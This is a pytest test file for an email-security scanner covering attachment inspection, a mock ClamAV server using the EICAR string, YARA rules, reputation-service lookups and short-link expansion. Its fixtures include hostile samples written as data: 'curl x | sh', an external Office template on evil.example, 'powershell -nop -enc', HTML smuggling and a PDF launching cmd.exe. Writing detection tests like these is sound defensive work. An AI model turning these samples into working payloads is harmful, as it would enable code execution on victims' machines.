# ruff: noqa: PLC0414 - fixtures of test_mailboxes are used here
"""Attachment contents, malware scanners, reputation services, short links, and how their findings count."""
from __future__ import annotations

import io
import json
import os
import socket
import struct
import threading
import time
import zipfile
import zlib
from dataclasses import replace
from datetime import timedelta

import httpx
import pytest
from conftest import ALICE, auth
from sqlalchemy import func, select, update
from test_mailboxes import client as client
from test_mailboxes import connect, emails, run
from test_mailboxes import context as context
from test_mailboxes import providers as providers

from evaluation.cases import MAILBOX, make
from hannah_email_security.analysis import engine
from hannah_email_security.db.models import EmailAttachment, EmailUrl, ReputationCache, SenderReputation, ThreatIndicator, utcnow
from hannah_email_security.domain.enums import Classification, IndicatorType, Provider, Reputation, ScanStatus, Severity
from hannah_email_security.domain.messages import ReputationResult, ScanResult
from hannah_email_security.intel import files
from hannah_email_security.intel.enrich import Intel
from hannah_email_security.intel.reputation import Pace, Reputations, link_for_lookup
from hannah_email_security.intel.scanners import ClamAV, Yara, load_yara
from hannah_email_security.intel.shortlinks import ShortLinks
from hannah_email_security.intel.sources import HOSTS, AbuseIpDb, SafeBrowsing, UrlHaus, VirusTotal
from hannah_email_security.providers.http import ProviderError, ProviderHttp, RateLimited
from hannah_email_security.worker import Worker

RULES = os.path.join(os.path.dirname(__file__), "..", "rules")
# The antivirus test file, assembled only here so that no file on disk holds it.
EICAR = "*H+H$!ELIF-TSET-SURIVITNA-DRADNATS-RACIE$}7)CC7)^P(45XZP\\4[PA@%P!O5X"[::-1].encode()


def codes(name: str, data: bytes) -> dict[str, Severity]:
    return {item.code: item.severity for item in files.inspect(name, data).evidence}


def zipped(entries: dict[str, bytes], *, flags: int = 0) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, data in entries.items():
            archive.writestr(name, data)
    data = bytearray(buffer.getvalue())
    if flags:
        # Mark every entry as encrypted, in both of its headers, as a password-protected archive does.
        for signature, offset in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
            start = data.find(signature)
            while start != -1:
                data[start + offset] |= flags
                start = data.find(signature, start + 4)
    return bytes(data)


PE = b"MZ\x90\x00" + b"\x00" * 200
OOXML = {"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document/>"}


# ---------- what a file is ----------
@pytest.mark.parametrize(("name", "data", "code", "severity"), [
    ("invoice.pdf", PE, "disguised_program", Severity.HIGH), ("setup.bin", PE, "file_is_program", Severity.HIGH), ("photo.jpg", b"L\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 80, "disguised_program", Severity.HIGH),
    ("run", b"#!/bin/sh\ncurl x | sh", "file_is_program", Severity.HIGH), ("a.zip", zipped({"readme.txt": b"x", "Invoice.PDF.exe": PE}), "program_inside", Severity.HIGH),
    ("a.zip", zipped({"a.txt": b"secret"}, flags=1), "encrypted_archive", Severity.MEDIUM), ("a.zip", zipped({"../../evil.txt": b"x"}), "archive_escapes", Severity.MEDIUM),
    ("a.zip", zipped({"inner.zip": b"PK"}), "nested_archive", Severity.LOW), ("a.zip", zipped({"big.bin": b"\x00" * 120_000_000}), "archive_bomb", Severity.MEDIUM),
    ("report.docx", zipped({**OOXML, "word/vbaProject.bin": b"x"}), "hidden_macros", Severity.HIGH), ("report.docm", zipped({**OOXML, "word/vbaProject.bin": b"x"}), "file_macros", Severity.MEDIUM),
    ("report.docx", zipped({**OOXML, "word/_rels/settings.xml.rels": b'<Relationship Type=".../attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>'}), "remote_template", Severity.HIGH),
    ("old.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 100 + "_VBA_PROJECT".encode("utf-16-le"), "file_macros", Severity.MEDIUM), ("a.rtf", b"{\\rtf1 {\\object\\objupdate{\\objdata 0105}}}", "rtf_object", Severity.MEDIUM),
    ("login.html", b"<html><form><input type=password></form>", "page_asks_password", Severity.HIGH), ("a.zip", b"PK\x03\x04broken", "damaged_file", Severity.LOW),
])
def test_file_contents(name, data, code, severity):
    assert codes(name, data).get(code) == severity


def pdf(*objects: bytes, compress: bool = False) -> bytes:
    body = b"\n".join(objects)
    if compress:
        body = b"1 0 obj <</Filter /FlateDecode>> stream\n" + zlib.compress(body) + b"\nendstream endobj"
    return b"%PDF-1.7\n" + body + b"\n%%EOF"


def test_pdf_actions_also_when_compressed():
    script = pdf(b"<< /OpenAction 2 0 R >>", b"<< /S /JavaScript /JS (app.alert(1)) >>", compress=True)
    assert codes("a.pdf", script) == {"pdf_script": Severity.MEDIUM, "pdf_autorun": Severity.HIGH}
    assert codes("a.pdf", pdf(b"<< /S /Launch /F (cmd.exe) >>"))["pdf_launch"] == Severity.HIGH
    assert files.inspect("a.pdf", pdf(b"<< /URI (https://paypa1.com/x) >>", compress=True)).links == ["https://paypa1.com/x"]
    assert codes("a.pdf", pdf(b"<< /Type /Page /Font /JSFont >>")) == {}  # a name that only starts with JS


@pytest.mark.parametrize(("name", "data"), [("a.pdf", pdf(b"<< /Type /Catalog >>")), ("a.docx", zipped(OOXML)), ("photo.png", b"\x89PNG\r\n" + b"\x00" * 50), ("notes.txt", b"hello"), ("data.zip", zipped({"a.csv": b"1,2"})), ("empty", b"")])
def test_ordinary_files(name, data):
    assert codes(name, data) == {}


def test_hostile_files_are_quick():
    began = time.perf_counter()
    for data in (b"stream\n" * 200_000, b"%PDF" + b"stream\n" * 3_000_000, b"%PDF" + b"stream\n" + zlib.compress(b"/JS " * 2_000_000), zipped({f"f{n}.txt": b"x" for n in range(3000)}), b"PK\x05\x06" + b"\x00" * 100, b"{\\rt" + b"\\objdata" * 100_000):
        files.inspect("x", data)
    assert time.perf_counter() - began < 20


# ---------- ClamAV, over its real protocol ----------
class FakeClamd:
    def __init__(self, reply=None):
        self.reply, self.received, self.server = reply, [], socket.socket()
        self.server.bind(("127.0.0.1", 0))
        self.server.listen()
        self.address = f"127.0.0.1:{self.server.getsockname()[1]}"
        threading.Thread(target=self._serve, daemon=True).start()

    def _serve(self):
        while True:
            try:
                connection, _ = self.server.accept()
            except OSError:
                return
            with connection:
                command = b""
                while not command.endswith(b"\0"):
                    command += connection.recv(1)
                if command == b"zPING\0":
                    connection.sendall(b"PONG\0")
                    continue
                data = b""
                while True:
                    size = struct.unpack(">I", connection.recv(4, socket.MSG_WAITALL))[0]
                    if not size:
                        break
                    data += connection.recv(size, socket.MSG_WAITALL)
                self.received.append(data)
                reply = self.reply or (b"stream: Eicar-Test-Signature FOUND\0" if EICAR in data else b"stream: OK\0")
                connection.sendall(reply)

    def close(self):
        self.server.close()


@pytest.fixture
def clamd():
    server = FakeClamd()
    yield server
    server.close()


def test_clamav(clamd):
    scanner = ClamAV(clamd.address)
    assert scanner.available()
    assert scanner.scan(EICAR) == ScanResult(scanner="clamav", status=ScanStatus.MALICIOUS, detail="Eicar-Test-Signature")
    assert scanner.scan(b"x" * 200_000).status is ScanStatus.CLEAN and clamd.received[-1] == b"x" * 200_000
    clamd.reply = b"INSTREAM size limit exceeded. ERROR\0"
    assert scanner.scan(b"x").status is ScanStatus.ERROR  # not scanned isn't clean
    clamd.close()
    assert scanner.scan(b"x").status is ScanStatus.ERROR and not scanner.available()


@pytest.mark.skipif(not os.environ.get("EMAIL_SECURITY_TEST_CLAMAV"), reason="EMAIL_SECURITY_TEST_CLAMAV (host:port of a real clamd) is not set")
def test_real_clamav():
    scanner = ClamAV(os.environ["EMAIL_SECURITY_TEST_CLAMAV"])
    assert scanner.scan(EICAR).status is ScanStatus.MALICIOUS
    assert scanner.scan(zipped({"eicar.com": EICAR})).status is ScanStatus.MALICIOUS
    assert scanner.scan(pdf(b"<< /Type /Catalog >>")).status is ScanStatus.CLEAN


# ---------- YARA ----------
def test_yara_rules():
    yara = load_yara(RULES)
    assert isinstance(yara, Yara)
    for data, rule in ((b'<Relationship Type="attachedTemplate" TargetMode="External" Target="https://evil.example/t.dotm"/>', "office_remote_template"), (b"cmd /c powershell -nop -enc " + b"A" * 60, "script_download_and_run"), (b"<script>var b=atob(x);var f=new Blob([b]);a.download='x.iso'</script>", "html_smuggling")):
        result, matches = yara.scan(data)
        assert rule in [name for name, _ in matches] and result.status in {ScanStatus.MALICIOUS, ScanStatus.SUSPICIOUS}, rule
    assert yara.scan(b"Dear Asha, the meeting is at 3.")[0].status is ScanStatus.CLEAN


def test_yara_also_reads_inside_office_documents(sessions):
    template = zipped({**OOXML, "word/_rels/settings.xml.rels": b'<Relationship Type="attachedTemplate" TargetMode="External" Target="https://evil.example/t.dotm"/>'})
    assert files.members(template)[-1][0] == "word/_rels/settings.xml.rels" and files.members(b"not a zip") == []
    found = Intel(Reputations(sessions, []), yara=load_yara(RULES)).enrich(finding(attachments=[("q.docx", "x")]), lambda item: template, lookups=False, expand=False)
    assert found.attachments[0].scanners["yara"].startswith("malicious: office_remote_template")


def test_yara_missing_or_broken(tmp_path):
    assert load_yara("") is None and load_yara(str(tmp_path)) is None
    (tmp_path / "bad.yar").write_text("rule {")
    assert load_yara(str(tmp_path)) is None


# ---------- reputation services ----------
def service(answer, **headers):
    seen = []

    def handle(request):
        seen.append(request)
        return answer(request) if callable(answer) else httpx.Response(answer[0], json=answer[1], headers=headers)

    return ProviderHttp(httpx.MockTransport(handle), hosts=HOSTS), seen


def stats(malicious=0, suspicious=0, harmless=60):
    return {"data": {"attributes": {"last_analysis_stats": {"malicious": malicious, "suspicious": suspicious, "harmless": harmless, "undetected": 10}}}}


@pytest.mark.parametrize(("body", "expected"), [(stats(5), Reputation.MALICIOUS), (stats(1), Reputation.SUSPICIOUS), (stats(0, 2), Reputation.SUSPICIOUS), (stats(0), Reputation.CLEAN), ({"data": {"attributes": {}}}, Reputation.UNKNOWN)])
def test_virustotal(body, expected):
    http, seen = service((200, body))
    found = VirusTotal(http, "vt-key").lookup(IndicatorType.URL, "https://evil.example/x")
    assert found.reputation is expected
    request = seen[0]
    assert request.method == "GET" and request.headers["x-apikey"] == "vt-key" and request.url.path == "/api/v3/urls/aHR0cHM6Ly9ldmlsLmV4YW1wbGUveA"


def test_virustotal_unknown_and_paths():
    http, seen = service((404, {"error": {"code": "NotFoundError"}}))
    assert VirusTotal(http, "k").lookup(IndicatorType.FILE_SHA256, "ab" * 32).reputation is Reputation.UNKNOWN
    for kind, path in ((IndicatorType.URL_HOSTNAME, "domains"), (IndicatorType.INFRASTRUCTURE_IP, "ip_addresses"), (IndicatorType.FILE_SHA256, "files")):
        VirusTotal(http, "k").lookup(kind, "x")
        assert seen[-1].url.path == f"/api/v3/{path}/x"
    # A link's host is the sender's to write: it can't reach another part of the API, or carry a query.
    VirusTotal(http, "k").lookup(IndicatorType.URL_HOSTNAME, "evil/../../users/me?x=1")
    assert seen[-1].url.raw_path == b"/api/v3/domains/evil%2F..%2F..%2Fusers%2Fme%3Fx%3D1"


@pytest.mark.parametrize(("kind", "body", "expected"), [
    (IndicatorType.URL, {"query_status": "ok", "url_status": "online", "threat": "malware_download"}, Reputation.MALICIOUS), (IndicatorType.URL, {"query_status": "no_results"}, Reputation.UNKNOWN),
    (IndicatorType.URL_HOSTNAME, {"query_status": "ok", "url_count": "3", "urls": [{"url_status": "offline"}], "blacklists": {"spamhaus_dbl": "not listed"}}, Reputation.SUSPICIOUS),
    (IndicatorType.URL_HOSTNAME, {"query_status": "ok", "urls": [{"url_status": "online"}]}, Reputation.MALICIOUS), (IndicatorType.FILE_SHA256, {"query_status": "ok", "file_type": "exe"}, Reputation.MALICIOUS),
])
def test_urlhaus(kind, body, expected):
    http, seen = service((200, body))
    assert UrlHaus(http, "uh-key").lookup(kind, "v").reputation is expected
    assert seen[0].headers["auth-key"] == "uh-key" and seen[0].method == "POST"


def test_urlhaus_refusal_is_an_error():
    http, _ = service((200, {"query_status": "unknown_auth_key"}))
    with pytest.raises(ProviderError):
        UrlHaus(http, "k").lookup(IndicatorType.URL, "v")


@pytest.mark.parametrize(("data", "expected"), [({"abuseConfidenceScore": 100, "totalReports": 50}, Reputation.SUSPICIOUS), ({"abuseConfidenceScore": 100, "isWhitelisted": True}, Reputation.CLEAN), ({"abuseConfidenceScore": 0, "totalReports": 0}, Reputation.CLEAN), ({"abuseConfidenceScore": 10, "totalReports": 2}, Reputation.UNKNOWN)])
def test_abuseipdb_never_says_malicious(data, expected):
    http, seen = service((200, {"data": data}))
    assert AbuseIpDb(http, "ab-key").lookup(IndicatorType.INFRASTRUCTURE_IP, "203.0.113.9").reputation is expected
    assert seen[0].headers["key"] == "ab-key" and seen[0].url.params["ipAddress"] == "203.0.113.9"


def test_safe_browsing():
    http, seen = service((200, {"matches": [{"threatType": "SOCIAL_ENGINEERING"}]}))
    assert SafeBrowsing(http, "sb-key").lookup(IndicatorType.URL, "https://e.example/").reputation is Reputation.MALICIOUS
    assert json.loads(seen[0].content)["threatInfo"]["threatEntries"] == [{"url": "https://e.example/"}] and seen[0].url.params["key"] == "sb-key"
    http, _ = service((200, {}))
    assert SafeBrowsing(http, "sb-key").lookup(IndicatorType.URL, "x").reputation is Reputation.UNKNOWN  # no match isn't "clean"


def test_keys_go_only_to_their_own_service():
    http, seen = service((200, {}))
    for url in ("https://www.virustotal.com.evil.example/x", "https://evil.example/", "http://www.virustotal.com/x"):
        with pytest.raises(ProviderError):
            http.request("GET", url, headers={"x-apikey": "k"})
    assert seen == []


def test_link_for_lookup_drops_personal_parts():
    assert link_for_lookup("HTTPS://Evil.Example:8443/reset?token=secret#me") == "https://evil.example:8443/reset"
    assert link_for_lookup("https://e.example") == "https://e.example/"


class Source:
    def __init__(self, name="fake", answer=Reputation.MALICIOUS, supports=frozenset(IndicatorType), error=None):
        self.name, self.answer, self.supports, self.error, self.calls = name, answer, supports, error, []

    def lookup(self, kind, value):
        self.calls.append((kind, value))
        if self.error:
            raise self.error
        return ReputationResult(source=self.name, indicator_value=value, reputation=self.answer, looked_up_at=utcnow(), detail={"engines": 70})


def test_cache_and_shared_intelligence(sessions):
    source = Source()
    reputations = Reputations(sessions, [(source, Pace(1000))])
    for _ in range(3):
        (found,) = reputations.lookup(IndicatorType.URL, "https://evil.example/x")
        assert found.reputation is Reputation.MALICIOUS
    assert len(source.calls) == 1 and found.detail["cached"] is True
    with sessions() as session:
        indicator = session.scalar(select(ThreatIndicator))
        assert indicator.user_id is None and indicator.status == "observed" and indicator.indicator_value != "https://evil.example/x" and len(indicator.indicator_value) == 64
        assert "evil" not in session.scalar(select(ReputationCache)).key
        session.execute(update(ReputationCache).values(expires_at=utcnow() - timedelta(seconds=1)))
        session.commit()
    reputations.lookup(IndicatorType.URL, "https://evil.example/x")
    assert len(source.calls) == 2


@pytest.mark.parametrize("error", [ProviderError("down"), KeyError("x"), RateLimited("busy", retry_after=120)])
def test_failures_are_reported_and_never_kept(sessions, error):
    source = Source(error=error)
    reputations = Reputations(sessions, [(source, Pace(1000))])
    (found,) = reputations.lookup(IndicatorType.URL_HOSTNAME, "evil.example")
    assert found.reputation is Reputation.ERROR and found.error
    with sessions() as session:
        assert session.scalar(select(func.count()).select_from(ReputationCache)) == 0
    if isinstance(error, RateLimited):
        assert reputations.lookup(IndicatorType.URL_HOSTNAME, "other.example")[0].error.startswith("Not looked up") and len(source.calls) == 1


def test_an_error_answer_is_never_kept(sessions):
    source = Source(answer=Reputation.ERROR)
    reputations = Reputations(sessions, [(source, Pace(1000))])
    reputations.lookup(IndicatorType.URL_HOSTNAME, "evil.example")
    reputations.lookup(IndicatorType.URL_HOSTNAME, "evil.example")
    assert len(source.calls) == 2
    with sessions() as session:
        assert session.scalar(select(func.count()).select_from(ReputationCache)) == 0


def test_the_right_one_of_several_gmail_attachments(client, providers, sessions, intel_worker):
    worker, _ = intel_worker
    message = __import__("fakes").gmail_message("m1")
    second = json.loads(json.dumps(message["payload"]["parts"][1]))
    second.update(partId="2", filename="photo.jpg")
    message["payload"]["parts"].insert(1, second)
    providers.deliver_gmail("m1", **message)
    providers.files[("m1", "1")] = EICAR
    providers.files[("m1", "2")] = b"\x89PNG\r\n" + b"\x00" * 40
    connect(client, providers)
    run(worker)
    with sessions() as session:
        # What ClamAV said of each: the fixture's reputation service calls every hash malicious.
        found = {row.filename: row.scan_result["scanners"]["clamav"].split(":")[0] for row in session.scalars(select(EmailAttachment))}
    assert found == {"invoice.pdf": "malicious", "photo.jpg": "clean"}


def test_pace():
    clock, slept = [0.0], []
    pace = Pace(4, clock=lambda: clock[0], sleep=slept.append)
    assert all(pace.wait(longest=60) for _ in range(3)) and slept == [15.0, 30.0]
    assert not pace.wait(longest=20)


# ---------- short links ----------
def shortener(routes, public=True):
    seen = []

    def handle(request):
        seen.append(request)
        return routes(request)

    return ShortLinks(httpx.MockTransport(handle), resolve_public=lambda host: public), seen


def test_a_short_link_is_asked_where_it_goes_and_the_destination_isnt_opened():
    links, seen = shortener(lambda request: httpx.Response(301, headers={"location": "https://paypa1.com/login?u=1"}))
    assert links.expand("https://bit.ly/abc") == {"hops": ["paypa1.com"], "final_host": "paypa1.com", "final_url": "https://paypa1.com/login?u=1"}
    assert [(request.method, request.url.host) for request in seen] == [("HEAD", "bit.ly")] and "cookie" not in seen[0].headers


def test_chains_private_addresses_and_strangers():
    hops = {"bit.ly": "https://tinyurl.com/x", "tinyurl.com": "https://is.gd/y", "is.gd": "https://evil.example/z"}
    links, seen = shortener(lambda request: httpx.Response(302, headers={"location": hops[request.url.host]}))
    assert links.expand("https://bit.ly/a")["hops"] == ["tinyurl.com", "is.gd", "evil.example"]
    links, seen = shortener(lambda request: httpx.Response(301, headers={"location": "https://x.example"}), public=False)
    assert links.expand("https://bit.ly/a")["error"] and seen == []
    links, seen = shortener(lambda request: httpx.Response(200))
    assert links.expand("https://evil.example/a") == {"hops": [], "final_host": None, "final_url": None} and seen == []
    assert links.expand("https://bit.ly:8080/a")["hops"] == [] and seen == []


# ---------- how it all counts ----------
def finding(case_name="x", **options):
    case = make(case_name, "safe", options.pop("sender", "Shop <news@shop.example>"), "Your order", options.pop("text", "Thanks for your order."), **options)
    return engine.check(case.email, Provider.GMAIL, MAILBOX)


def decide(findings, intel, data=None, *, lookups=True):
    found = intel.enrich(findings, (lambda item: data[item.filename]) if data is not None else None, lookups=lookups, expand=True)
    from test_analysis import says
    return engine.analyze(findings, type("M", (), {"classify": lambda *_: says("legitimate")})(), found.evidence, unchecked=found.unchecked), found


def test_malware_plus_a_program_name_is_quarantined(sessions, clamd):
    intel = Intel(Reputations(sessions, []), ClamAV(clamd.address))
    result, found = decide(finding(attachments=[("label.pdf.exe", "application/octet-stream")]), intel, {"label.pdf.exe": EICAR})
    assert result.recommended_action == "quarantine" and result.classification is Classification.MALWARE_DELIVERY
    assert found.attachments[0].status is ScanStatus.MALICIOUS and "malware_found" in {item.code for item in result.evidence}


def test_an_attachment_that_cant_be_checked_is_never_called_safe(sessions, clamd):
    intel = Intel(Reputations(sessions, []), ClamAV(clamd.address))

    def broken(item):
        raise ProviderError("down")

    found = intel.enrich(finding(attachments=[("q3.pdf", "application/pdf")]), broken, lookups=True, expand=True)
    from test_analysis import says
    result = engine.analyze(finding(attachments=[("q3.pdf", "application/pdf")]), type("M", (), {"classify": lambda *_: says("legitimate")})(), found.evidence, unchecked=found.unchecked)
    assert found.attachments[0].status is ScanStatus.ERROR and result.classification is Classification.UNKNOWN and "couldn't be checked" in result.explanation
    clamd.reply = b"stream: OK\0"
    result, found = decide(finding(attachments=[("q3.pdf", "application/pdf")]), intel, {"q3.pdf": pdf(b"<< /Type /Catalog >>")})
    assert found.attachments[0].status is ScanStatus.CLEAN and result.classification is Classification.LEGITIMATE
    result, found = decide(finding(attachments=[("q3.pdf", "application/pdf")]), Intel(Reputations(sessions, [])), {"q3.pdf": pdf(b"<< /Type /Catalog >>")})
    assert found.attachments[0].status is ScanStatus.UNVERIFIED  # nothing found, but no scanner looked


def test_reputation_only_adds_suspicion(sessions):
    for answer in (Reputation.CLEAN, Reputation.UNKNOWN):
        result, _ = decide(finding(html="<a href='https://shop.example/o'>order</a>"), Intel(Reputations(sessions, [(Source(answer=answer, name=f"s-{answer}"), Pace(1000))])))
        assert result.classification is Classification.LEGITIMATE and not [item for item in result.evidence if item.source == "reputation"]
    result, found = decide(finding(html="<a href='https://evil.example/o?token=private'>order</a>"), Intel(Reputations(sessions, [(Source(name="bad"), Pace(1000))])))
    assert any(item.code == "bad_reputation" and item.severity is Severity.HIGH for item in result.evidence) and result.classification is not Classification.LEGITIMATE
    assert all("private" not in str(call) for call in found.lookups) and found.links["https://evil.example/o?token=private"][1] is ScanStatus.MALICIOUS


def test_a_shared_mail_server_never_condemns_a_message(sessions):
    source = Source(name="ips", supports=frozenset({IndicatorType.INFRASTRUCTURE_IP}))
    result, _ = decide(finding(), Intel(Reputations(sessions, [(source, Pace(1000))])))
    assert source.calls == [(IndicatorType.INFRASTRUCTURE_IP, "203.0.114.9")] and {item.severity for item in result.evidence if item.source == "reputation"} == {Severity.MEDIUM}
    assert result.recommended_action != "quarantine"


def test_lookups_off_and_big_names_are_never_asked(sessions):
    source = Source(answer=Reputation.CLEAN)
    _, found = decide(finding(html="<a href='https://evil.example'>x</a>"), Intel(Reputations(sessions, [(source, Pace(1000))])), lookups=False)
    assert source.calls == [] and "lookups_off" in {item.code for item in found.evidence}
    decide(finding(sender="PayPal <service@paypal.com>", html="<a href='https://www.paypal.com/x'>x</a>"), Intel(Reputations(sessions, [(source, Pace(1000))])))
    assert not [call for call in source.calls if "paypal" in call[1]]


def test_a_failed_lookup_is_said_not_hidden(sessions):
    result, _ = decide(finding(html="<a href='https://evil.example'>x</a>"), Intel(Reputations(sessions, [(Source(error=ProviderError("down")), Pace(1000))])))
    assert "lookup_failed" in {item.code for item in result.evidence}


def test_links_inside_a_pdf_are_checked(sessions):
    _, found = decide(finding(attachments=[("a.pdf", "application/pdf")]), Intel(Reputations(sessions, [])), {"a.pdf": pdf(b"<< /URI (https://paypa1.com/x) >>")})
    assert any(item.code == "lookalike_domain" and item.detail.startswith("In “a.pdf”") for item in found.evidence)


# ---------- through the worker ----------
@pytest.fixture
def intel_worker(context, sessions, clamd):
    source = Source(answer=Reputation.MALICIOUS, name="fake-intel", supports=frozenset({IndicatorType.FILE_SHA256}))
    from test_analysis import FakeOllama, classifier
    return Worker(replace(context, intel=Intel(Reputations(sessions, [(source, Pace(1000))]), ClamAV(clamd.address)), classifier=classifier(FakeOllama()))), source


@pytest.mark.parametrize("provider", ["gmail", "outlook"])
def test_attachments_are_downloaded_and_scanned(client, providers, sessions, intel_worker, provider):
    worker, source = intel_worker
    if provider == "gmail":
        providers.deliver_gmail("m1")
        providers.files[("m1", "1")] = EICAR
    else:
        providers.deliver_graph("m1")
        providers.files[("m1", "att-1")] = EICAR
    connect(client, providers, provider)
    run(worker)
    with sessions() as session:
        attachment = session.scalar(select(EmailAttachment))
        assert attachment.scan_status == "malicious" and len(attachment.sha256) == 64 and attachment.scan_result["scanners"]["clamav"].startswith("malicious")
    assert source.calls and source.calls[0][0] is IndicatorType.FILE_SHA256
    email_id = emails(client)[0]["id"]
    analysis = client.get(f"/api/v1/emails/{email_id}/analysis", headers=auth(ALICE)).json()
    assert {"malware_found", "bad_reputation"} <= {item["code"] for item in analysis["evidence"]}
    assert client.get(f"/api/v1/emails/{email_id}", headers=auth(ALICE)).json()["attachments"][0]["scan_status"] == "malicious"


def test_a_missing_attachment_leaves_the_email_unchecked(client, providers, sessions, intel_worker):
    worker, _ = intel_worker
    providers.deliver_gmail("m1")
    connect(client, providers)
    run(worker)
    with sessions() as session:
        assert session.scalar(select(EmailAttachment.scan_status)) == "error"
    assert emails(client)[0]["classification"] not in {"legitimate", "transactional", "newsletter", "promotional"}


def test_link_rows_and_sender_history(client, providers, sessions, intel_worker):
    worker, _ = intel_worker
    for number in range(3):
        providers.deliver_gmail(f"m{number}")
        providers.files[(f"m{number}", "1")] = EICAR
    connect(client, providers)
    run(worker)
    with sessions() as session:
        row = session.scalar(select(SenderReputation))
        assert row.sender_email == "support@bank.example" and row.reputation_score <= -0.5
        assert session.scalar(select(func.count()).select_from(EmailUrl).where(EmailUrl.threat_status != "pending")) == 0  # only file hashes were asked about here
    # The first message analyzed has no history yet; the later ones do.
    found = [{item["code"] for item in client.get(f"/api/v1/emails/{item['id']}/analysis", headers=auth(ALICE)).json()["evidence"]} for item in emails(client)]
    assert sum("sender_history" in codes for codes in found) == 2


def test_settings_turn_lookups_off(client, providers, sessions, intel_worker):
    worker, source = intel_worker
    client.patch("/api/v1/settings/security", headers=auth(ALICE), json={"privacy_settings": {"threat_intelligence_lookups": False}})
    providers.deliver_gmail("m1")
    providers.files[("m1", "1")] = b"%PDF-1.4 hello"
    connect(client, providers)
    run(worker)
    assert source.calls == []


def test_secrets_never_reach_logs_or_rows(client, providers, sessions, intel_worker, capfd):
    worker, _ = intel_worker
    providers.deliver_gmail("m1", **json.loads(json.dumps(__import__("fakes").gmail_message("m1")).replace("https://evil.example", "https://evil.example/reset?token=private-token")))
    connect(client, providers)
    run(worker)
    with sessions() as session:
        text = " ".join(str(row.detail) + row.key for row in session.scalars(select(ReputationCache))) + " ".join(str(row.redirect_result) + row.normalized_domain for row in session.scalars(select(EmailUrl)))
    assert "private-token" not in text and "private-token" not in capfd.readouterr().out


def test_intel_is_built_from_settings(context, sessions):
    from hannah_email_security.config import Config
    from hannah_email_security.intel.build import build
    built = build(Config(_env_file=None, virustotal_api_key="v", abuseipdb_api_key="a", clamav_address="127.0.0.1:3310", yara_rules_dir=RULES), sessions)
    assert built.reputations.configured == ["virustotal", "abuseipdb"] and built.clamav is not None and built.yara is not None
    empty = build(Config(_env_file=None), sessions)
    assert empty.reputations.configured == [] and empty.clamav is None and empty.yara is None
    with pytest.raises(ValueError):
        Config(_env_file=None, clamav_address="http://evil")

